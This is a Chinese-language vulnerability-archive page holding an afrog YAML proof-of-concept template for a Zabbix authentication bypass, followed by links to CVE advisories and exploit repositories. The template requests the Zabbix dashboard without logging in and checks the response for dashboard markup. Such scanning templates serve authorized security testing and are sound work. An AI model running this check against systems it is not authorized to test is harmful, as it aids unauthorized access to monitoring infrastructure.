---
title: 'zabbix-authentication-bypass: Zabbix authentication Bypass'
cve: ''
severity: 高危
type: ''
vendor: zabbix
product: zabbix
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/unauthorized/zabbix-authentication-bypass.yaml
biupoc_url: https://poc.biu.life/ti/D7Ni1nbJzJWbsxbIBQF_lMXr0weL3akjLljDixOtGluK-em367Su7bZl4JTjuRpZN4FVPY1ckB2bNn8zy_x5
references:
- https://www.sentinelone.com/vulnerability-database/cve-2022-23134/
- https://github.com/K3ysTr0K3R/CVE-2019-17382-EXPLOIT
- https://pentest-tools.com/vulnerabilities-exploits/zabbix-44-authentication-bypass_23025
- https://www.exploit-db.com/exploits/47467
- https://www.rapid7.com/db/vulnerabilities/zabbix-cve-2022-23131/
- https://blog.zabbix.com/zabbix-security-advisories-regarding-cve-2022-23131-and-cve-2022-23134/19720/
- https://nvd.nist.gov/vuln/detail/cve-2022-23131
- https://github.com/Vulnmachines/Zabbix-CVE-2022-23131
- https://beaglesecurity.com/blog/vulnerability/zabbix-authentication-bypass.html
- https://www.sentinelone.com/vulnerability-database/cve-2026-23925/
---

# zabbix-authentication-bypass: Zabbix authentication Bypass

> 数据来源：[BiuPoC](https://poc.biu.life/ti/D7Ni1nbJzJWbsxbIBQF_lMXr0weL3akjLljDixOtGluK-em367Su7bZl4JTjuRpZN4FVPY1ckB2bNn8zy_x5) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：zabbix
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Zabbix authentication Bypass

## PoC

```yaml
id: zabbix-authentication-bypass

info:
  name: Zabbix authentication Bypass
  author: FiveAourThe
  severity: high
  verified: true
  reference:
    - https://www.secpod.com/blog/zabbix-authentication-bypass-vulnerability/
  description: |-
    Zabbix authentication Bypass
  tags: zabbix,unauth
  created: 2023/07/07

rules:
  r0:
    request:
      method: GET
      path: /zabbix.php?action=dashboard.view&dashboardid=1
    expression: response.status == 200 && response.body.bcontains(bytes("<a class=\"top-nav-zbbshare\" target=\"_blank\" title=\"Zabbix Share\" href=\"https://share.zabbix.com/\">Share</a>")) && response.body.bcontains(b"<title>Dashboard</title>")
expression: r0()
```

独立文件：[`pocs/2025/2025_zabbix-authentication-bypass-zabbix-authentication-bypass.yaml`](../../pocs/2025/2025_zabbix-authentication-bypass-zabbix-authentication-bypass.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/unauthorized/zabbix-authentication-bypass.yaml
- https://www.sentinelone.com/vulnerability-database/cve-2022-23134/
- https://github.com/K3ysTr0K3R/CVE-2019-17382-EXPLOIT
- https://pentest-tools.com/vulnerabilities-exploits/zabbix-44-authentication-bypass_23025
- https://www.exploit-db.com/exploits/47467
- https://www.rapid7.com/db/vulnerabilities/zabbix-cve-2022-23131/
- https://blog.zabbix.com/zabbix-security-advisories-regarding-cve-2022-23131-and-cve-2022-23134/19720/
- https://nvd.nist.gov/vuln/detail/cve-2022-23131
- https://github.com/Vulnmachines/Zabbix-CVE-2022-23131
- https://beaglesecurity.com/blog/vulnerability/zabbix-authentication-bypass.html
- https://www.sentinelone.com/vulnerability-database/cve-2026-23925/
